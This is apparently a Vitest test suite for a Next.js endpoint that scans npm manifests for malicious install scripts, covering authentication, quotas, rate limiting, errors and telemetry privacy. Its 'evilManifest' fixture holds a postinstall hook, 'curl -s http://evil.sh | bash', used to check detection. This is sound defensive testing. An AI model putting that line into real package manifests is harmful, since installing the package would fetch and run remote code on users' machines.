import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest';
import path from 'path';
import fs from 'fs';
import Database from 'better-sqlite3';
import { NextRequest } from 'next/server';
import { createApiToken } from '@/lib/auth/api-tokens';
import { setPhase, currentMonth } from '@/lib/db';
import {
  clearRemoteScanTelemetry,
  getRemoteScanSnapshot,
} from '@/lib/scanner/remote_scan_telemetry';
import { createScanQueue } from '@/lib/scanner/remote_scan_queue';
import { POST } from './route';
import {
  checkRemoteScanRateLimit,
  resetRemoteScanRateLimit,
  resetScanQueueForTesting,
  setScanQueueForTesting,
} from '@/lib/scanner/remote-scan-route-state';

const TEST_DB_PATH = path.join(__dirname, '..', '..', '..', '..', 'tmp-test-remote-scan-route.db');

const routeMocks = vi.hoisted(() => ({
  getAuthUser: vi.fn(),
  getEffectivePlan: vi.fn(),
  getLocalUserPlan: vi.fn(),
}));

vi.mock('@/lib/plan-gate', () => ({
  getAuthUser: routeMocks.getAuthUser,
  getEffectivePlan: routeMocks.getEffectivePlan,
  getLocalUserPlan: routeMocks.getLocalUserPlan,
}));

// Wrap runRemoteManifestScan so one test can force an engine error; every other
// test delegates to the real engine.
const svcMocks = vi.hoisted(() => ({
  runRemoteManifestScan: vi.fn(),
}));

vi.mock('@/lib/scanner/remote_scan_service', async () => {
  const actual = await vi.importActual<
    typeof import('@/lib/scanner/remote_scan_service')
  >('@/lib/scanner/remote_scan_service');
  return {
    ...actual,
    runRemoteManifestScan: svcMocks.runRemoteManifestScan.mockImplementation(
      (manifest: string) => actual.runRemoteManifestScan(manifest),
    ),
  };
});

let db: Database.Database;

// Isolate this suite's SQLite writes to its own file (same pattern as the
// lookup route tests). The full vitest run shares the real ~/.sentinel/web.db
// across parallel workers, so without isolation these rows would race with
// other suites over the same file.
vi.mock('@/lib/local-db', async () => {
  const actual = await vi.importActual('@/lib/local-db');
  const origGetDb = (actual as { getDb: () => Database.Database }).getDb;
  return {
    ...(actual as object),
    getDb: () => db || origGetDb(),
  };
});

function createSqliteDb(): Database.Database {
  const testDb = new Database(TEST_DB_PATH);
  testDb.pragma('journal_mode = WAL');
  testDb.exec(`
    CREATE TABLE IF NOT EXISTS api_tokens (
      id TEXT PRIMARY KEY,
      subject_id TEXT NOT NULL,
      token_hash TEXT NOT NULL UNIQUE,
      label TEXT,
      scopes TEXT NOT NULL DEFAULT '["consumer"]',
      expires_at INTEGER NOT NULL,
      created_at INTEGER NOT NULL,
      last_used_at INTEGER
    );
    CREATE TABLE IF NOT EXISTS usage_logs (
      id TEXT PRIMARY KEY,
      user_id TEXT NOT NULL,
      month TEXT NOT NULL,
      scans_count INTEGER NOT NULL DEFAULT 0,
      api_calls INTEGER NOT NULL DEFAULT 0,
      storage_bytes INTEGER NOT NULL DEFAULT 0,
      updated_at TEXT
    );
    CREATE TABLE IF NOT EXISTS daily_scan_logs (
      id TEXT PRIMARY KEY,
      user_id TEXT NOT NULL,
      scan_date TEXT NOT NULL,
      scan_count INTEGER NOT NULL DEFAULT 0,
      updated_at TEXT
    );
    CREATE TABLE IF NOT EXISTS remote_scan_stats (
      day TEXT PRIMARY KEY,
      stats_json TEXT NOT NULL
    );
  `);
  return testDb;
}

const evilManifest = JSON.stringify({
  name: 'evil-pkg',
  version: '1.0.0',
  scripts: { postinstall: 'curl -s http://evil.sh | bash' },
});
const safeManifest = JSON.stringify({
  name: 'safe-pkg',
  version: '1.0.0',
  scripts: { postinstall: 'echo done' },
});

function makeRequest(body: unknown, bearer?: string): NextRequest {
  return new NextRequest('http://localhost/api/scan/remote', {
    method: 'POST',
    body: typeof body === 'string' ? body : JSON.stringify(body),
    headers: bearer ? { authorization: `Bearer ${bearer}` } : {},
  });
}

function p95(values: number[]): number {
  const sorted = values.slice().sort((a, b) => a - b);
  const idx = Math.min(sorted.length - 1, Math.ceil(0.95 * sorted.length) - 1);
  return sorted[idx];
}

function usageRow(subjectId: string): { scansCount: number; apiCalls: number } | undefined {
  return db
    .prepare(
      'SELECT scans_count as scansCount, api_calls as apiCalls FROM usage_logs WHERE user_id = ? AND month = ?',
    )
    .get(subjectId, currentMonth()) as { scansCount: number; apiCalls: number } | undefined;
}

function exhaustQuota(subjectId: string): void {
  db.prepare(
    'INSERT INTO usage_logs (id, user_id, month, scans_count, api_calls, storage_bytes) VALUES (?, ?, ?, 0, ?, 0)',
  ).run(`q-${subjectId}`, subjectId, currentMonth(), 100000);
}

describe('POST /api/scan/remote (route logic)', () => {
  let createdTokenIds: string[];

  beforeEach(() => {
    createdTokenIds = [];
    try {
      if (db) db.close();
    } catch {
      /* ignore */
    }
    try {
      fs.unlinkSync(TEST_DB_PATH);
    } catch {
      /* fresh start */
    }
    db = createSqliteDb();
    setPhase('usage_logs', 'sqlite');
    setPhase('daily_scan_logs', 'sqlite');
    clearRemoteScanTelemetry();
    resetRemoteScanRateLimit();
    resetScanQueueForTesting();
    routeMocks.getAuthUser.mockReset().mockResolvedValue(null);
    routeMocks.getEffectivePlan.mockReset();
    routeMocks.getLocalUserPlan.mockReset().mockResolvedValue('ENTERPRISE');
    svcMocks.runRemoteManifestScan.mockClear();
  });

  afterEach(() => {
    for (const id of createdTokenIds) {
      try {
        db.prepare('DELETE FROM api_tokens WHERE id = ?').run(id);
      } catch {
        /* ignore */
      }
    }
    try {
      clearRemoteScanTelemetry();
    } catch {
      /* ignore */
    }
    resetRemoteScanRateLimit();
    resetScanQueueForTesting();
    try {
      db.close();
    } catch {
      /* ignore */
    }
    try {
      fs.unlinkSync(TEST_DB_PATH);
    } catch {
      /* cleanup */
    }
  });

  async function paidToken(subjectId = 'paid-user'): Promise<string> {
    routeMocks.getEffectivePlan.mockResolvedValue('ENTERPRISE');
    const created = await createApiToken({ subjectId });
    createdTokenIds.push(created.id);
    return created.token;
  }

  it('401 with the exact body when there is no caller', async () => {
    const res = await POST(makeRequest({ format: 'npm', manifest: safeManifest }));
    expect(res.status).toBe(401);
    expect(await res.json()).toEqual({ error: 'Invalid or expired API token.' });
  });

  it('401 for an invalid bearer token', async () => {
    const res = await POST(makeRequest({ format: 'npm', manifest: safeManifest }, 'sntl_garbage'));
    expect(res.status).toBe(401);
    expect(await res.json()).toEqual({ error: 'Invalid or expired API token.' });
  });

  it('401 for an expired bearer token', async () => {
    const created = await createApiToken({ subjectId: 'expired', expiresInDays: -1 });
    createdTokenIds.push(created.id);
    const res = await POST(makeRequest({ format: 'npm', manifest: safeManifest }, created.token));
    expect(res.status).toBe(401);
  });

  it('403 license gate fires BEFORE quota and body validation for a token-mode caller', async () => {
    routeMocks.getEffectivePlan.mockResolvedValue(null);
    const created = await createApiToken({ subjectId: 'free-user' });
    createdTokenIds.push(created.id);
    exhaustQuota('free-user');

    const res = await POST(
      makeRequest({ format: 'npm', manifest: evilManifest }, created.token),
    );
    expect(res.status).toBe(403);
    expect(await res.json()).toEqual({
      error: 'No active subscription. Choose a plan to continue.',
      code: 'NO_ACTIVE_SUBSCRIPTION',
    });
    expect(usageRow('free-user')?.apiCalls ?? 0).toBe(100000);
    expect(getRemoteScanSnapshot(30).total).toBe(0);
  });

  it('200 for a token-mode caller with a paid plan: complete MALICIOUS result, usage + telemetry recorded once', async () => {
    const token = await paidToken();

    const res = await POST(makeRequest({ format: 'npm', manifest: evilManifest }, token));
    expect(res.status).toBe(200);
    const json = (await res.json()) as Record<string, unknown>;
    expect(json.status).toBe('complete');
    expect(json.verdict).toBe('MALICIOUS');
    expect(json.format).toBe('npm');
    expect(json.engineVersion).toBe('sentinel-engine-1.0.0');
    expect(json.riskScore).toBeGreaterThan(0);
    expect(json.confidence).toBeGreaterThan(0);
    expect(json.jobId).toMatch(/^[0-9a-f-]{36}$/i);
    expect(Array.isArray(json.findings)).toBe(true);
    expect((json.findings as unknown[]).length).toBeGreaterThan(0);
    expect(json.manifest).toBeUndefined();

    const usage = usageRow('paid-user');
    expect(usage).toMatchObject({ apiCalls: 1, scansCount: 1 });

    const snap = getRemoteScanSnapshot(30);
    expect(snap.total).toBe(1);
    expect(snap.success).toBe(1);
    expect(snap.failed).toBe(0);
  });

  it('usage is incremented exactly once per successful scan', async () => {
    const token = await paidToken();
    const first = await POST(makeRequest({ format: 'npm', manifest: safeManifest }, token));
    const second = await POST(makeRequest({ format: 'npm', manifest: safeManifest }, token));
    expect(first.status).toBe(200);
    expect(second.status).toBe(200);
    expect(await second.json()).toMatchObject({ verdict: 'KNOWN_SAFE', findings: [] });
    expect(usageRow('paid-user')).toMatchObject({ apiCalls: 2, scansCount: 2 });
    expect(getRemoteScanSnapshot(30).total).toBe(2);
  });

  it('a signed-in session without a plan is denied by the capability gate', async () => {
    routeMocks.getAuthUser.mockResolvedValue({ provider: 'SUPABASE', subjectId: 'web-user' });
    routeMocks.getEffectivePlan.mockResolvedValue(null);

    const res = await POST(makeRequest({ format: 'npm', manifest: safeManifest }));
    expect(res.status).toBe(403);
    expect(await res.json()).toEqual({
      error: 'No active subscription. Choose a plan to continue.',
      code: 'NO_ACTIVE_SUBSCRIPTION',
    });
    expect(usageRow('web-user')).toBeUndefined();
  });

  it('400 for a malformed JSON body', async () => {
    const token = await paidToken();
    const res = await POST(makeRequest('not-json', token));
    expect(res.status).toBe(400);
    expect(await res.json()).toEqual({ error: 'Invalid request body.' });
  });

  it('400 for a missing manifest', async () => {
    const token = await paidToken();
    const res = await POST(makeRequest({ format: 'npm' }, token));
    expect(res.status).toBe(400);
    expect(await res.json()).toEqual({ error: 'Manifest is required.' });
  });

  it('400 for an unsupported format', async () => {
    const token = await paidToken();
    const res = await POST(makeRequest({ format: 'go', manifest: safeManifest }, token));
    expect(res.status).toBe(400);
    expect(await res.json()).toEqual({ error: "Unsupported format 'go'. Supported: ['npm']." });
  });

  it('413 for a manifest larger than 256KB, before the engine runs', async () => {
    const token = await paidToken();
    const huge = 'a'.repeat(262145);
    const res = await POST(makeRequest({ format: 'npm', manifest: huge }, token));
    expect(res.status).toBe(413);
    const body = (await res.json()) as { error?: string; limitBytes?: number };
    expect(body.error).toContain('Manifest too large.');
    expect(body.error).toContain('262144');
    expect(body.limitBytes).toBe(262144);
    expect(usageRow('paid-user')).toBeUndefined();
    expect(getRemoteScanSnapshot(30).total).toBe(0);
  });

  it('429 when the monthly API quota is exhausted', async () => {
    const token = await paidToken();
    exhaustQuota('paid-user');

    const res = await POST(makeRequest({ format: 'npm', manifest: safeManifest }, token));
    expect(res.status).toBe(429);
    expect(await res.json()).toEqual({ error: 'Monthly API quota exhausted.', code: 'PULSOS_EXHAUSTED', used: 100000, limit: 100000 });
    expect(getRemoteScanSnapshot(30).quotaBlocked).toBe(1);
  });

  it('429 rate limit after 10 requests, with Retry-After: 60', async () => {
    const token = await paidToken();
    for (let i = 0; i < 10; i++) {
      const ok = await POST(makeRequest({ format: 'npm', manifest: safeManifest }, token));
      expect(ok.status).toBe(200);
    }

    const res = await POST(makeRequest({ format: 'npm', manifest: safeManifest }, token));
    expect(res.status).toBe(429);
    expect(res.headers.get('Retry-After')).toBe('60');
    expect(await res.json()).toEqual({ error: 'Rate limit exceeded. Retry shortly.' });
    expect(getRemoteScanSnapshot(30).rateLimited).toBe(1);
  });

  it('checkRemoteScanRateLimit reports retry-after once the window is full', () => {
    for (let i = 0; i < 10; i++) {
      expect(checkRemoteScanRateLimit('token:rate-user').allowed).toBe(true);
    }
    expect(checkRemoteScanRateLimit('token:rate-user')).toEqual({
      allowed: false,
      retryAfterSeconds: 60,
    });
  });

  it('503 with the exact body when the scan queue is saturated', async () => {
    setScanQueueForTesting(createScanQueue({ maxDepth: 0 }));
    const token = await paidToken();

    const res = await POST(makeRequest({ format: 'npm', manifest: safeManifest }, token));
    expect(res.status).toBe(503);
    expect(await res.json()).toEqual({ error: 'Scan engine is busy. Retry shortly.' });
    expect(usageRow('paid-user')).toMatchObject({ apiCalls: 0, scansCount: 0 });
    expect(getRemoteScanSnapshot(30).busyRejected).toBe(1);
  });

  it('503 with the exact body when a scan job exceeds the queue timeout', async () => {
    setScanQueueForTesting(
      createScanQueue({ maxDepth: 4, concurrency: 1, timeoutMs: 20 })
    );
    svcMocks.runRemoteManifestScan.mockImplementationOnce(() => new Promise(() => {}));
    const token = await paidToken();

    const res = await POST(makeRequest({ format: 'npm', manifest: safeManifest }, token));
    expect(res.status).toBe(503);
    expect(await res.json()).toEqual({ error: 'Scan timed out.' });
    expect(usageRow('paid-user')).toMatchObject({ apiCalls: 0, scansCount: 0 });
    expect(getRemoteScanSnapshot(30).busyRejected).toBe(1);
  });

  it('500 with the exact body and a telemetry failure record when the engine throws', async () => {
    const token = await paidToken();
    svcMocks.runRemoteManifestScan.mockImplementationOnce(() => {
      throw new Error('engine boom');
    });

    const res = await POST(makeRequest({ format: 'npm', manifest: safeManifest }, token));
    expect(res.status).toBe(500);
    expect(await res.json()).toEqual({ error: 'Scan failed.' });
    expect(usageRow('paid-user')).toMatchObject({ apiCalls: 0, scansCount: 0 });
    const snap = getRemoteScanSnapshot(30);
    expect(snap.total).toBe(1);
    expect(snap.success).toBe(0);
    expect(snap.failed).toBe(1);
  });

  it('telemetry stores only aggregates — no manifest or package name ever lands in the snapshot', async () => {
    const token = await paidToken();
    const res = await POST(makeRequest({ format: 'npm', manifest: evilManifest }, token));
    expect(res.status).toBe(200);

    const serialized = JSON.stringify(getRemoteScanSnapshot(30));
    expect(serialized).not.toContain('evil-pkg');
    expect(serialized).not.toContain('http://evil.sh');
    expect(serialized).not.toContain('curl');

    const rows = db
      .prepare('SELECT stats_json FROM remote_scan_stats')
      .all() as Array<{ stats_json: string }>;
    expect(rows.length).toBeGreaterThan(0);
    for (const row of rows) {
      const text = row.stats_json;
      expect(text).not.toContain('evil-pkg');
      expect(text).not.toContain('curl');
      expect(text).not.toContain('http://evil.sh');
    }
  });

  it('perf sanity: ~200KB benign manifest completes fast (p95 < 15000ms)', async () => {
    const token = await paidToken();
    const big = JSON.stringify({
      name: 'big-pkg',
      scripts: { postinstall: 'echo done' },
      description: 'x'.repeat(200_000),
    });
    expect(Buffer.byteLength(big, 'utf8')).toBeGreaterThan(190_000);
    expect(Buffer.byteLength(big, 'utf8')).toBeLessThanOrEqual(262144);

    const latencies: number[] = [];
    for (let i = 0; i < 5; i++) {
      const start = performance.now();
      const res = await POST(makeRequest({ format: 'npm', manifest: big }, token));
      expect(res.status).toBe(200);
      const json = (await res.json()) as Record<string, unknown>;
      expect(json.verdict).toBe('KNOWN_SAFE');
      latencies.push(performance.now() - start);
    }
    expect(p95(latencies)).toBeLessThan(15000);
  });
});
